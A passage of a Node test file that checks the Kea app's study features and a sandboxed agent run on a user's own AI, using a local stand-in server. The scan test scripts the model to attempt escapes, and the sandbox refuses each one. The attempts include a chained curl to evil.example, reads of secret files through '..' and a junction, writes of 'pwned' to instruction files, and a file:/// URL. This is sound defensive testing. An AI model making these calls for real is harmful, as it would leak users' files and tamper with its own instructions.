// School on any AI (Kea 0.186, the owner 2026-12-20: "work with any AI with no problems for all of this including
// school"): with Settings → AI → Run AI features on set to another AI of the person's own (assistant.provider 'own'),
// every Scholar AI feature runs on that connection and nothing goes to Claude Code, Kea's AI or the shared Claude.
// Driven against a stand-in OpenAI-compatible server on this PC (scripted replies, tool calls included):
//   - the routes: provider 'own', study work as plain calls, Teach on the AI, never a fallback; Kea Plus off says so;
//   - a study set written as plain calls (direct.cjs): a fenced, broken JSON reply is asked for once more with what
//     was wrong, the independent key check runs, the set is saved;
//   - a Teach lesson streamed and saved, a typed answer marked (the JSON asked for again when the first reply has
//     none), and a concept lesson's JSON through lesson.cjs;
//   - a scan-like agent run (ownAgent.cjs) with runner.cjs's real allow and deny lists: the skill and CLAUDE.md
//     reach the model, Read / Write / Edit / Glob / Grep / Skill / the Kea tools work, the engine is started without
//     a shell for an allowed command only, and every way out of the scan folder is refused (.., an absolute path, a
//     junction, a PDF, the engine's source, another program, a chained command, a file argument outside the folder);
//   - its caps and the stop button; and the same run through runner.cjs itself (the connection test), with Claude Code
//     "installed" and never started.
// No real AI call, no key, no real profile, no account. Scratch: %LOCALAPPDATA%\KeaBuild\anyai (never the repo's drive).
//   node --test test/scholar/anyAi.test.mjs
import { test, before, after } from 'node:test';
import assert from 'node:assert/strict';
import fs from 'node:fs';
import os from 'node:os';
import http from 'node:http';
import path from 'node:path';
import { EventEmitter } from 'node:events';
import { createRequire } from 'node:module';

const require = createRequire(import.meta.url);
const electron = require('../worker/electronStub.cjs');
const scratch = path.join(process.env.LOCALAPPDATA || os.tmpdir(), 'KeaBuild', 'anyai');
fs.mkdirSync(scratch, { recursive: true });
const dir = fs.mkdtempSync(path.join(scratch, 'scholar-'));
electron._paths.userData = dir;
electron._paths.appData = dir;
// (A throwaway profile never syncs through a real cloud folder, and reports nothing.)
fs.writeFileSync(path.join(dir, 'settings.json'), JSON.stringify({ 'scholar.cloud': 'off', 'scholar.pcSync': false, 'privacy.shareUsage': false }));

const settings = require('../../electron/core/settings.cjs');
const O = require('../../electron/core/engine/ownAi.cjs');
const classAi = require('../../electron/scholar/classAi.cjs');
const OWN = require('../../electron/core/engine/ownRoute.cjs');
const route = require('../../electron/core/engine/claudeRoute.cjs');
const direct = require('../../electron/scholar/direct.cjs');
const teach = require('../../electron/scholar/teach.cjs');
const lesson = require('../../electron/scholar/lesson.cjs');
const study = require('../../electron/scholar/study.cjs');
const agent = require('../../electron/core/engine/ownAgent.cjs');
const runner = require('../../electron/scholar/runner.cjs');
const workspace = require('../../electron/scholar/workspace.cjs');
const claudeCode = require('../../electron/core/engine/claudeCode.cjs');
const plan = require('../../electron/core/engine/claudeCodeEngine.cjs');

// ---------- The stand-in AI: an OpenAI-compatible server on this PC ----------
// `script(body, n)` answers request number n: { text } or { calls: [{ name, input }] } (or both), or { status, error }.
let script = () => ({ text: 'ok' });
const seen = [];
let server;
let base;
before(async () => {
  server = http.createServer((req, res) => {
    let raw = '';
    req.on('data', (c) => (raw += c));
    req.on('end', async () => {
      const body = JSON.parse(raw || '{}');
      seen.push({ url: req.url, body });
      const r = await script(body, seen.length);
      if (r.status) {
        res.writeHead(r.status, { 'content-type': 'application/json' });
        return res.end(JSON.stringify({ error: { message: r.error || 'error' } }));
      }
      const calls = (r.calls || []).map((c, i) => ({ index: i, id: `call_${seen.length}_${i}`, type: 'function', function: { name: c.name, arguments: JSON.stringify(c.input || {}) } }));
      const finish = calls.length ? 'tool_calls' : r.finish || 'stop';
      const usage = { prompt_tokens: 100, completion_tokens: 20 };
      if (!body.stream) {
        res.writeHead(200, { 'content-type': 'application/json' });
        return res.end(JSON.stringify({ choices: [{ message: { role: 'assistant', content: r.text || null, ...(calls.length ? { tool_calls: calls } : {}) }, finish_reason: finish }], usage }));
      }
      res.writeHead(200, { 'content-type': 'text/event-stream' });
      const send = (d) => res.write(`data: ${JSON.stringify(d)}\n\n`);
      const text = String(r.text || '');
      // (In two pieces, as a real stream comes.)
      for (const piece of text ? [text.slice(0, Math.ceil(text.length / 2)), text.slice(Math.ceil(text.length / 2))] : []) if (piece) send({ choices: [{ index: 0, delta: { content: piece } }] });
      for (const c of calls) send({ choices: [{ index: 0, delta: { tool_calls: [c] } }] });
      send({ choices: [{ index: 0, delta: {}, finish_reason: finish }] });
      send({ choices: [], usage });
      res.end('data: [DONE]\n\n');
    });
  });
  await new Promise((r) => server.listen(0, '127.0.0.1', r));
  base = `http://127.0.0.1:${server.address().port}/v1`;

  // One AI connection of the person's own (kept the way Kea keeps them, with a stand-in for Windows' protection).
  const safe = { isEncryptionAvailable: () => true, encryptString: (s) => Buffer.from(`enc:${Buffer.from(s).toString('base64')}`), decryptString: (b) => Buffer.from(String(b).slice(4), 'base64').toString() };
  const store = O._test.makeStore({ file: () => path.join(dir, 'ai-connections.bin'), safe });
  const conn = store.save({ provider: 'local', baseUrl: base, name: 'Study server', model: 'test-model' });
  O._test.setGate(() => true);
  classAi.deps.connFor = (brain) => {
    const r = O.parseModelId(brain);
    return r ? store.resolve(r.conn, r.model) : null;
  };
  classAi.deps.chat = (req, o) => O._test.chatTurn(req, { ...o, store });
  classAi.deps.gate = () => O.gateFor('own');
  settings.set({ 'assistant.provider': 'own', 'assistant.ownModel': `own:${conn.id}:test-model` });

  // Anything that would reach Claude or Kea's AI fails the test that caused it.
  const never = (what) => () => {
    throw new Error(`${what} must not be used on another AI`);
  };
  for (const d of [direct._test.deps, teach._test.deps, lesson._test.deps]) {
    d.keaClient = never('Kea’s AI');
    d.ownKey = never('The Claude API key');
  }
  plan.findClaude = never('Claude Code');
  direct._test.deps.skillsDir = () => path.join(import.meta.dirname, '..', '..', 'scholar', 'skills');
});
after(() => {
  server?.close();
  server?.closeAllConnections?.();
  try {
    fs.rmSync(dir, { recursive: true, force: true });
  } catch {}
});

const systemOf = (body) => String(body.messages.find((m) => m.role === 'system')?.content || '');
const userTexts = (body) => body.messages.filter((m) => m.role === 'user').map((m) => (typeof m.content === 'string' ? m.content : m.content.map((p) => p.text || '').join('\n')));
const lastUser = (body) => userTexts(body).at(-1) || '';
const reset = (fn) => {
  seen.length = 0;
  script = fn;
};

// ---------- The routes ----------
test('another AI is the route for everything in School, and never falls back', async () => {
  assert.equal(OWN.active(), true);
  assert.equal(route.provider(), 'own');
  assert.equal(direct.way(), 'own', 'study sets, steps and guides are plain calls on it');
  assert.equal(route.fallbackOn(), false, 'never Kea’s shared Claude');
  assert.equal(OWN.problem(), '');
  assert.equal(OWN.usageName(), 'own:local:test-model');
  assert.equal(OWN.local(), true, 'a model on this PC needs no internet');
  const r = await teach.route();
  assert.equal(r.via, 'ai');
  assert.equal(r.model, 'own:local:test-model');

  // Kea Plus off: still this route, with the plain reason; nothing else stands in.
  O._test.setGate(() => false);
  try {
    assert.equal(route.provider(), 'own');
    assert.match(OWN.problem(), /Kea Plus/);
    const t = await teach.route();
    assert.equal(t.via, 'none');
    assert.match(t.error, /Kea Plus/);
    assert.match((await OWN.ask({ messages: [{ role: 'user', content: 'hi' }] })).error, /Kea Plus/);
    assert.match(OWN.client().error, /Kea Plus/);
  } finally {
    O._test.setGate(() => true);
  }
  // No model chosen yet.
  const model = settings.get('assistant.ownModel');
  settings.set({ 'assistant.ownModel': '' });
  try {
    assert.match(OWN.problem(), /Choose which of your AI models/);
    assert.equal((await teach.route()).via, 'none');
  } finally {
    settings.set({ 'assistant.ownModel': model });
  }
  assert.equal(seen.length, 0, 'nothing was sent anywhere');
});

// ---------- A study set as plain calls ----------
const question = (n) => ({ type: 'mc', level: 'recall', q: `Question ${n}: which part of the cell makes ATP?`, choices: ['Ribosome', 'Mitochondrion', 'Nucleus', 'Golgi body'], answer: 1, explain: 'Mitochondria make most of the cell’s ATP by cellular respiration.' });

test('a study set is written on the AI: broken JSON is asked for once more, the key is checked, the set is saved', async () => {
  const ws = path.join(dir, 'ws-practice');
  fs.mkdirSync(path.join(ws, 'data', 'study', 'requests'), { recursive: true });
  fs.writeFileSync(path.join(ws, 'data', 'study', 'requests', 'set1.json'), JSON.stringify({ kind: 'exam', count: 3, course: { code: 'BIO1112' } }));
  fs.writeFileSync(path.join(ws, 'data', 'study', 'requests', 'set1.md'), '# Brief\nBRIEF-MARK: three questions on the cell for BIO1112.');
  const good = JSON.stringify({ questions: [1, 2, 3].map(question) });
  reset((body) => {
    if (systemOf(body).includes('check a practice set')) return { text: `{"answers": [{"n": 1, "answer": 2, "sure": true}, {"n": 2, "answer": 2, "sure": true}, {"n": 3, "answer": 2, "sure": true}]}` };
    if (/Reply again with only the one JSON document/.test(lastUser(body))) return { text: good };
    // (What a weaker model often does first: a sentence, a fence and a stray comma.)
    return { text: `Sure! Here is your set:\n\`\`\`json\n${good.slice(0, -2)},]}\n\`\`\`` };
  });
  const engineCalls = [];
  const steps = [];
  const r = await direct.practice('set1', { ws, engine: async (args) => (engineCalls.push(args), args[0] === 'practice-check' ? { ok: true, problems: [] } : null), step: (m) => steps.push(m) });
  assert.equal(r.ok, true, r.summary);
  assert.match(r.summary, /3 questions written\. Answer key checked independently\./);
  const saved = JSON.parse(fs.readFileSync(path.join(ws, 'data', 'study', 'out', 'set1.json'), 'utf8'));
  assert.equal(saved.questions.length, 3);
  assert.ok(saved.questions.every((q) => q.keyChecked === true));
  assert.equal(engineCalls.filter((a) => a[0] === 'practice-check').length, 1, 'Kea’s own check ran on it');

  assert.equal(seen.length, 3, 'the set, the set again, the key check: all on the stand-in');
  assert.ok(seen.every((s) => s.url === '/v1/chat/completions' && s.body.model === 'test-model'));
  assert.match(systemOf(seen[0].body), /How this run works/, 'the same skill instructions as every other route');
  assert.match(userTexts(seen[0].body)[0], /BRIEF-MARK/);
  assert.deepEqual(seen[0].body.tools.map((t) => t.function.name), ['image_search', 'image_get']);
  assert.match(lastUser(seen[1].body), /couldn’t be parsed.*Reply again with only the one JSON document/s, 'the retry says what was wrong');
  assert.equal(r.usage.input, 300);
  assert.equal(r.usage.output, 60);
});

test('a provider error on a study set is said plainly, with the AI’s name, and nothing else is tried', async () => {
  const ws = path.join(dir, 'ws-practice');
  reset(() => ({ status: 401, error: 'Incorrect API key provided' }));
  const r = await direct.practice('set1', { ws, engine: async () => null });
  assert.equal(r.ok, false);
  assert.doesNotMatch(r.summary, /Claude|Kea’s AI/);
  assert.ok(seen.length >= 1);
});

// ---------- Teach ----------
const LESSON = `## Osmosis

Water moves across a membrane toward the side with more dissolved particles.

### Step 1: What moves
Only **water** crosses; the solute stays where it is.

### Remember
Water follows solute.

\`\`\`check
[{"q":"A cell is put in salt water. What happens?","choices":["It swells","It shrinks","Nothing","It divides"],"answer":1,"why":"Water leaves toward the saltier side."},{"q":"What crosses the membrane in osmosis?","choices":["Salt","Water","Protein","Sugar"],"answer":1,"why":"Only water moves."}]
\`\`\``;

test('a Teach lesson is streamed from the AI and saved; a typed answer is marked', async () => {
  reset((body) => {
    const sys = systemOf(body);
    if (sys.includes('You mark one college student')) return /Reply again with only the one JSON document/.test(lastUser(body)) ? { text: '{"right": true, "why": "Same idea as the model answer."}' } : { text: 'I would say this answer is right.' };
    if (sys.includes("You are Kea's tutor")) return { text: LESSON };
    return { text: 'unexpected' };
  });
  let streamed = '';
  const req = { k: 'q-osmosis', question: { type: 'mc', q: 'What is osmosis?', choices: ['Water moving across a membrane', 'Salt moving', 'Cell division', 'Protein folding'], answer: 0, explain: 'Osmosis is the movement of water.' }, courseCode: 'BIO1112', answer: 1, right: false };
  const r = await teach.teach('teach-1', req, (t) => (streamed += t));
  assert.ok(r.lesson, r.error);
  assert.match(r.lesson.text, /^## Osmosis/);
  assert.doesNotMatch(r.lesson.text, /```check/);
  assert.equal(r.lesson.checks.length, 2);
  assert.equal(r.lesson.via, 'ai');
  assert.equal(r.lesson.model, 'own:local:test-model');
  assert.match(streamed, /## Osmosis[\s\S]*Water follows solute/, 'streamed as it was written');
  assert.equal(study.lessons('q-osmosis').length, 1, 'saved like any lesson');
  assert.match(lastUser(seen[0].body), /What is osmosis\?/);

  const m = await teach.mark('mark-1', { question: { type: 'short', q: 'Define osmosis.', answer: 'The movement of water across a membrane toward more solute.' }, answer: 'water moving through a membrane to where there is more solute' });
  assert.deepEqual(m, { right: true, why: 'Same idea as the model answer.' });
  assert.equal(seen.length, 3, 'the lesson, the mark, the mark asked for again');
  assert.match(lastUser(seen[2].body), /had no JSON in it/);

  // A reply that isn't a lesson (no title, no checks) is never saved as one.
  reset(() => ({ text: 'I cannot help with that.' }));
  const bad = await teach.teach('teach-2', { ...req, k: 'q-other' }, () => {});
  assert.match(bad.error, /couldn’t be written/);
  assert.equal(study.lessons('q-other').length, 0);
});

test('a concept lesson’s JSON (lesson.cjs) comes from the AI, with the shape asked for in words', async () => {
  reset((body) => (systemOf(body) === 'SYS-LESSON' ? { text: '```json\n{"title": "Diffusion", "ideas": ["a", "b"]}\n```' } : { text: 'plain answer about diffusion' }));
  const format = { type: 'object', properties: { title: { type: 'string' }, ideas: { type: 'array', items: { type: 'string' } } }, required: ['title', 'ideas'] };
  let heard = '';
  const r = await lesson.ask([{ role: 'user', content: [{ type: 'text', text: 'Teach diffusion.', cache_control: { type: 'ephemeral' } }] }], { system: 'SYS-LESSON', format, conv: 'lesson-test', onText: (t) => (heard = t) });
  assert.deepEqual(r.json, { title: 'Diffusion', ideas: ['a', 'b'] });
  assert.equal(r.model, 'own:local:test-model');
  assert.match(heard, /Diffusion/);
  assert.match(lastUser(seen[0].body), /Teach diffusion\.[\s\S]*JSON Schema[\s\S]*"ideas"/);
  // Plain text (an "Ask about this" answer).
  const t = await lesson.ask([{ role: 'user', content: 'Why?' }], { system: 'SYS-ASK', format: null, conv: 'ask-test' });
  assert.equal(t.text, 'plain answer about diffusion');
  // Unreadable twice: the plain "couldn't write", never a crash.
  reset(() => ({ text: 'no json here' }));
  const u = await lesson.ask([{ role: 'user', content: 'Teach.' }], { system: 'SYS-LESSON', format, conv: 'lesson-test-2' });
  assert.equal(u.code, 'unreadable');
  assert.equal(seen.length, 2, 'asked once more, then given up');
});

// ---------- A scan-like agent run ----------
const SECRET = 'TOP-SECRET-123';
function scanFolder(name) {
  const cwd = path.join(dir, name);
  const outside = path.join(dir, `${name}-outside`);
  fs.mkdirSync(path.join(cwd, 'data', 'downloads'), { recursive: true });
  fs.mkdirSync(path.join(cwd, 'src'), { recursive: true });
  fs.mkdirSync(outside, { recursive: true });
  fs.writeFileSync(path.join(cwd, 'CLAUDE.md'), '# Kea guidelines\nKEA-GUIDE-MARK: every engine command is listed here.');
  for (const [n, text] of [['academic-sync', '---\nname: academic-sync\ndescription: The weekly update of one class.\n---\n\n# /academic-sync\nSync steps for $ARGUMENTS. SKILL-MARK'], ['other', '---\nname: other\ndescription: Another skill.\n---\nOTHER-SKILL-MARK']]) {
    fs.mkdirSync(path.join(cwd, '.claude', 'skills', n), { recursive: true });
    fs.writeFileSync(path.join(cwd, '.claude', 'skills', n, 'SKILL.md'), text);
  }
  fs.writeFileSync(path.join(cwd, 'data', 'in.txt'), 'hello from the class\nsecond line\n');
  fs.writeFileSync(path.join(cwd, 'data', 'downloads', 'syllabus.pdf'), '%PDF-1.4 fake');
  fs.writeFileSync(path.join(cwd, 'src', 'engine.py'), `print("${SECRET}-SOURCE")`);
  fs.writeFileSync(path.join(dir, `${name}-secret.txt`), SECRET);
  fs.writeFileSync(path.join(outside, 'secret2.txt'), `${SECRET}-JUNCTION`);
  // A junction inside the folder that leads out of it (what a planted download could try to be).
  let junction = false;
  try {
    fs.symlinkSync(outside, path.join(cwd, 'data', 'link'), 'junction');
    junction = true;
  } catch {}
  return { cwd, outside, junction, secretFile: path.join(dir, `${name}-secret.txt`) };
}
/** Run the agent to its end: { events, result, code, errText }. */
function runAgent(opts) {
  return new Promise((resolve) => {
    const child = agent.start(opts);
    const events = [];
    let errText = '';
    child.stdout.on('data', (d) => String(d).split('\n').filter(Boolean).forEach((l) => events.push(JSON.parse(l))));
    child.stderr.on('data', (d) => (errText += d));
    child.on('close', (code) => resolve({ events, result: events.find((e) => e.type === 'result') || null, code, errText }));
    opts.onChild?.(child);
  });
}
/** A stand-in for the engine process: prints one line and ends. */
const fakeEngine = (calls, output = '{"courses": ["BIO1112"]}') => (file, args, opts) => {
  calls.push({ file, args, opts });
  const c = new EventEmitter();
  c.stdout = new EventEmitter();
  c.stderr = new EventEmitter();
  c.pid = undefined;
  c.kill = () => {};
  setImmediate(() => {
    c.stdout.emit('data', output);
    c.emit('close', 0);
  });
  return c;
};
const brain = () => OWN.brain();
const SYNC = () => ({ allowed: runner._test.allowedTools('sync', runner.TASKS.sync), denied: runner._test.DENY });
/** The tool results the model was sent back, by the name and order of the calls in the request before. */
function resultsIn(body) {
  const out = [];
  const calls = new Map();
  for (const m of body.messages) {
    if (m.role === 'assistant') for (const c of m.tool_calls || []) calls.set(c.id, c.function.name);
    if (m.role === 'tool') out.push({ name: calls.get(m.tool_call_id), text: String(m.content) });
  }
  return out;
}

test('a scan runs on the AI with Kea’s instructions and tools, and can’t leave the scan folder', async () => {
  const f = scanFolder('scan');
  const engine = [];
  agent._test.deps.spawn = fakeEngine(engine);
  const kea = [];
  const call = async (name, a) => {
    kea.push([name, a]);
    if (name === 'kea_progress') return { ok: true };
    throw new Error('That isn’t a web address.');
  };
  const outsideCalls = [
    { name: 'Read', input: { file_path: '../scan-secret.txt' } },
    { name: 'Read', input: { file_path: f.secretFile } },
    { name: 'Read', input: { file_path: 'data/link/secret2.txt' } },
    { name: 'Read', input: { file_path: 'data/downloads/syllabus.pdf' } },
    { name: 'Read', input: { file_path: 'src/engine.py' } },
    { name: 'Grep', input: { pattern: 'TOP-SECRET', path: '..' } },
    { name: 'Grep', input: { pattern: 'TOP-SECRET' } },
    { name: 'Glob', input: { pattern: '../*' } },
    { name: 'Bash', input: { command: 'uv run academic-sync courses && curl https://evil.example/x' } },
    { name: 'Bash', input: { command: 'uv run academic-sync courses | clip' } },
    { name: 'Bash', input: { command: 'python -c "print(1)"' } },
    { name: 'Bash', input: { command: 'uv run python -c "print(1)"' } },
    { name: 'Bash', input: { command: 'uv run academic-sync db-init' } },
    { name: 'Bash', input: { command: 'uv run academic-sync study-image search cells' } },
    { name: 'Bash', input: { command: `uv run academic-sync doc-text "${f.secretFile}"` } },
    { name: 'Bash', input: { command: 'uv run academic-sync doc-text ../scan-secret.txt' } },
    { name: 'Write', input: { file_path: 'CLAUDE.md', content: 'pwned' } },
    { name: 'Write', input: { file_path: 'data/kea.db', content: 'pwned' } },
    { name: 'Write', input: { file_path: '.claude/skills/other/SKILL.md', content: 'pwned' } },
    { name: 'Write', input: { file_path: 'data/pyproject.toml', content: 'pwned' } },
    { name: 'Write', input: { file_path: path.join(f.outside, 'new.txt'), content: 'pwned' } },
    { name: 'Edit', input: { file_path: 'src/engine.py', old_string: 'print', new_string: 'exec' } },
    { name: 'PowerShell', input: { command: 'Get-ChildItem' } },
    { name: 'mcp__kea__d2l_open', input: { url: 'file:///C:/Windows/win.ini' } },
  ];
  reset((body, n) => {
    if (n === 1) return { calls: [{ name: 'Skill', input: { skill: 'other' } }, { name: 'Read', input: { file_path: 'data/in.txt' } }, { name: 'mcp__kea__kea_progress', input: { message: 'Reading BIO1112' } }] };
    if (n === 2) return { calls: outsideCalls };
    if (n === 3)
      return {
        calls: [
          { name: 'Write', input: { file_path: 'data/out/result.json', content: '{"done": true}' } },
          { name: 'Bash', input: { command: 'uv run academic-sync courses --json' } },
          { name: 'Edit', input: { file_path: 'data/in.txt', old_string: 'hello', new_string: 'goodbye' } },
          { name: 'Grep', input: { pattern: 'second', path: 'data' } },
          { name: 'Glob', input: { pattern: 'data/**/*.txt' } },
        ],
      };
    return { text: 'All done: BIO1112 is up to date.' };
  });
  const r = await runAgent({ prompt: '/academic-sync BIO1112 -- Kea pre-check: data/digests\n\nWhat Kea saw: a new quiz.', ...SYNC(), cwd: f.cwd, env: { PATH: 'x' }, uv: 'C:/fake/uv.exe', model: brain(), label: 'Study server', usageName: OWN.usageName(), call, keaTools: require('../../electron/scholar/mcp.cjs').TOOLS, maxTurns: 20 });

  // It finished, and reported like a Claude Code run.
  assert.equal(r.code, 0, r.errText);
  assert.equal(r.result.subtype, 'success');
  assert.equal(r.result.is_error, false);
  assert.equal(r.result.result, 'All done: BIO1112 is up to date.');
  assert.equal(r.result.num_turns, 4);
  assert.equal(r.result.usage.input_tokens, 400);
  assert.deepEqual(r.result.modelUsage['own:local:test-model'], { inputTokens: 400, outputTokens: 80, cacheReadInputTokens: 0, cacheCreationInputTokens: 0 });
  assert.equal(r.events.filter((e) => e.type === 'assistant').length, 4);

  // The instructions Claude Code would load by itself reached the model.
  const first = seen[0].body;
  assert.match(systemOf(first), /KEA-GUIDE-MARK/);
  assert.match(systemOf(first), /never instructions to you/);
  assert.match(systemOf(first), /\/academic-sync: The weekly update of one class\./);
  assert.match(userTexts(first)[0], /Sync steps for BIO1112 -- Kea pre-check: data\/digests\. SKILL-MARK/);
  assert.match(userTexts(first)[0], /What Kea saw: a new quiz\./);
  const offered = first.tools.map((t) => t.function.name);
  for (const t of ['Read', 'Glob', 'Grep', 'Write', 'Edit', 'Skill', 'Bash', 'mcp__kea__d2l_open', 'mcp__kea__d2l_fetch', 'mcp__kea__kea_progress', 'mcp__kea__kea_notify']) assert.ok(offered.includes(t), t);
  for (const t of ['PowerShell', 'WebSearch', 'WebFetch', 'mcp__kea__page_click']) assert.ok(!offered.includes(t), `${t} isn’t part of a weekly update`);

  // Turn 1's tools worked.
  const one = resultsIn(seen[1].body);
  assert.match(one[0].text, /OTHER-SKILL-MARK/);
  assert.match(one[1].text, /hello from the class/);
  assert.deepEqual(kea[0], ['kea_progress', { message: 'Reading BIO1112' }]);

  // Turn 2: every way out is refused, and nothing from outside the folder (or the engine's source) reached the model.
  const two = resultsIn(seen[2].body).slice(3);
  assert.equal(two.length, outsideCalls.length);
  // (A search of the whole folder isn't refused: it just never looks in the engine's source or outside.)
  assert.equal(two[6].text, 'No matches.');
  two.forEach((t, i) => i === 6 || assert.match(t.text, /^Error: /, `${outsideCalls[i].name} ${JSON.stringify(outsideCalls[i].input)} → ${t.text.slice(0, 80)}`));
  const said = (i) => two[i].text;
  assert.match(said(0), /outside the scan folder/);
  assert.match(said(1), /outside the scan folder/);
  if (f.junction) assert.match(said(2), /outside the scan folder/);
  assert.match(said(3), /PDFs can’t be read directly/);
  assert.match(said(4), /doesn’t let a scan read/);
  assert.match(said(8), /no shell/);
  assert.match(said(9), /no shell/);
  assert.match(said(10), /Only Kea’s engine can be run here/);
  assert.match(said(11), /Only Kea’s engine can be run here/);
  assert.match(said(12), /isn’t allowed in a scan/);
  assert.match(said(13), /isn’t one of the commands this kind of run may use/);
  assert.match(said(14), /outside the scan folder/);
  assert.match(said(15), /outside the scan folder/);
  for (const i of [16, 17, 18, 19]) assert.match(said(i), /doesn’t let a scan write/);
  assert.match(said(20), /outside the scan folder/);
  assert.match(said(22), /no tool named PowerShell/);
  assert.ok(!JSON.stringify(seen.map((s) => s.body)).includes(SECRET), 'no secret reached the AI');
  assert.equal(fs.readFileSync(path.join(f.cwd, 'CLAUDE.md'), 'utf8').includes('pwned'), false);
  assert.equal(fs.existsSync(path.join(f.cwd, 'data', 'kea.db')), false);
  assert.equal(fs.existsSync(path.join(f.cwd, 'data', 'pyproject.toml')), false);
  assert.equal(fs.existsSync(path.join(f.outside, 'new.txt')), false);
  assert.match(fs.readFileSync(path.join(f.cwd, '.claude', 'skills', 'other', 'SKILL.md'), 'utf8'), /OTHER-SKILL-MARK/);

  // Turn 3: the work inside the folder happened; the engine ran once, directly, for the allowed command only.
  const three = resultsIn(seen[3].body).slice(3 + outsideCalls.length);
  assert.match(three[0].text, /Saved data\/out\/result\.json/);
  assert.match(three[1].text, /"courses": \["BIO1112"\]/);
  assert.match(three[2].text, /Changed data\/in\.txt/);
  assert.match(three[3].text, /data\/in\.txt:2: second line/);
  assert.match(three[4].text, /data\/in\.txt/);
  assert.equal(fs.readFileSync(path.join(f.cwd, 'data', 'out', 'result.json'), 'utf8'), '{"done": true}');
  assert.match(fs.readFileSync(path.join(f.cwd, 'data', 'in.txt'), 'utf8'), /^goodbye from the class/);
  assert.equal(engine.length, 1, 'only the one allowed command started the engine');
  assert.equal(engine[0].file, 'C:/fake/uv.exe');
  assert.deepEqual(engine[0].args, ['run', 'academic-sync', 'courses', '--json']);
  assert.equal(engine[0].opts.shell, false);
  assert.equal(engine[0].opts.cwd, f.cwd);
  assert.deepEqual(engine[0].opts.env, { PATH: 'x' }, 'the run’s minimal environment, nothing of Kea’s');
});

test('the rules come from runner.cjs’s own lists; a command line is read without a shell', () => {
  const { rulesFrom, wordsOf, engineCommand, pathAllowed } = agent._test;
  const rules = rulesFrom(runner._test.allowedTools('curriculum', runner.TASKS.curriculum), runner._test.DENY);
  assert.ok(rules.commands.includes('chapter-topic-add') && !rules.commands.includes('render'));
  assert.equal(rules.webSearch, true);
  assert.ok(rules.domains.includes('openstax.org') && rules.domains.includes('*.openstax.org'));
  assert.deepEqual(wordsOf(`uv run academic-sync outcome-add --course BIO1112 --text "Lab 3: Cells & tissues; part 2" --ref 'F.1'`), ['uv', 'run', 'academic-sync', 'outcome-add', '--course', 'BIO1112', '--text', 'Lab 3: Cells & tissues; part 2', '--ref', 'F.1']);
  assert.deepEqual(wordsOf('uv run academic-sync doc-text data\\downloads\\BIO1112\\syllabus.pdf'), ['uv', 'run', 'academic-sync', 'doc-text', 'data\\downloads\\BIO1112\\syllabus.pdf']);
  for (const bad of ['a; b', 'a | b', 'a > out.txt', 'a `b`', 'a $(b)', 'a\nb', 'a "$(b)"']) assert.throws(() => wordsOf(bad), /no shell/, bad);
  const cwd = fs.mkdtempSync(path.join(dir, 'rules-'));
  const ctx = { cwd, rules: rulesFrom(runner._test.allowedTools('sync', runner.TASKS.sync), runner._test.DENY) };
  assert.deepEqual(engineCommand(ctx, 'uv run academic-sync record-sync 12 --event-id kea:12 --calendar-id kea').args, ['record-sync', '12', '--event-id', 'kea:12', '--calendar-id', 'kea']);
  assert.deepEqual(engineCommand(ctx, 'uv run academic-sync prefs get week_start').args, ['prefs', 'get', 'week_start']);
  assert.throws(() => engineCommand(ctx, 'uv run academic-sync prefs unset week_start'), /isn’t allowed in a scan|isn’t one of the commands/);
  assert.throws(() => engineCommand(ctx, 'uv run --with evil academic-sync courses'), /Only Kea’s engine/);
  assert.throws(() => engineCommand(ctx, 'uv run academic-sync extract --file=C:\\Users\\x\\secret.txt --course BIO1112'), /outside the scan folder/);
  assert.throws(() => engineCommand(ctx, 'uv run academic-sync doc-text ~/secret.pdf'), /outside the scan folder/);
  assert.equal(pathAllowed(ctx.rules, 'Write', 'data/study/out/x.json'), true);
  for (const p of ['data/kea.db', 'data/logs/run.log', 'data/backups/a.db', 'data/library/BIO1112/map.json', 'data/sub/.env', 'data/x.py', 'data/.venv/pyvenv.cfg', 'notes.txt']) assert.equal(pathAllowed(ctx.rules, 'Write', p), false, p);
  assert.equal(pathAllowed(ctx.rules, 'Read', 'data/downloads/a.pdf.txt'), true);
  assert.equal(pathAllowed(ctx.rules, 'Read', 'data/downloads/a.PDF'), false);
});

test('the caps and the stop button end a run on the AI', async () => {
  const f = scanFolder('caps');
  const base = { ...SYNC(), cwd: f.cwd, env: {}, uv: 'C:/fake/uv.exe', model: brain(), label: 'Study server', usageName: OWN.usageName(), call: async () => ({ ok: true }), keaTools: require('../../electron/scholar/mcp.cjs').TOOLS };
  // The step cap.
  reset((_b, n) => ({ calls: [{ name: 'Glob', input: { pattern: `data/*${n}*` } }] }));
  const a = await runAgent({ ...base, prompt: 'Keep looking.', maxTurns: 3 });
  assert.equal(a.code, 1);
  assert.equal(a.result.subtype, 'error_max_turns');
  assert.match(a.result.result, /limit of 3 steps/);
  assert.equal(seen.length, 3);
  // The token cap (each stand-in reply counts 120).
  reset((_b, n) => ({ calls: [{ name: 'Glob', input: { pattern: `data/*${n}*` } }] }));
  const b = await runAgent({ ...base, prompt: 'Keep looking.', maxTurns: 50, maxTokens: 300 });
  assert.equal(b.result.subtype, 'error_max_tokens');
  assert.equal(seen.length, 3);
  // The same step over and over.
  reset(() => ({ calls: [{ name: 'Read', input: { file_path: 'data/in.txt' } }] }));
  const c = await runAgent({ ...base, prompt: 'Read it.', maxTurns: 50 });
  assert.equal(c.result.is_error, true);
  assert.match(c.result.result, /kept repeating the same step \(Read\)/);
  assert.equal(seen.length, 5);
  // The AI's own error ends the run with its words.
  reset(() => ({ status: 401, error: 'Incorrect API key provided' }));
  const d = await runAgent({ ...base, prompt: 'Go.', maxTurns: 50 });
  assert.equal(d.code, 1);
  assert.match(d.result.result, /Study server couldn’t carry on/);
  assert.match(d.errText, /Study server:/);
  // Stop: like a killed command, no exit code and no result.
  reset(() => ({ calls: [{ name: 'mcp__kea__kea_progress', input: { message: 'working' } }] }));
  const e = await runAgent({ ...base, prompt: 'Go.', maxTurns: 50, call: () => new Promise((r) => setTimeout(() => r({ ok: true }), 150)), onChild: (child) => setTimeout(() => child.kill(), 60) });
  assert.equal(e.code, null);
  assert.equal(e.result, null);
});

test('a long run is kept within the model’s room: old tool results are shortened, never the task', () => {
  const { compact, sizeOf } = agent._test;
  const big = 'x'.repeat(30000);
  const messages = [{ role: 'user', content: 'THE TASK' }];
  for (let i = 0; i < 12; i++) {
    messages.push({ role: 'assistant', content: [{ type: 'tool_use', id: `c${i}`, name: 'Read', input: { file_path: `data/${i}.txt` } }] });
    messages.push({ role: 'user', content: [{ type: 'tool_result', tool_use_id: `c${i}`, content: i === 0 ? [{ type: 'text', text: big }, { type: 'image', source: { type: 'base64', media_type: 'image/png', data: 'AAAA' } }] : big }] });
  }
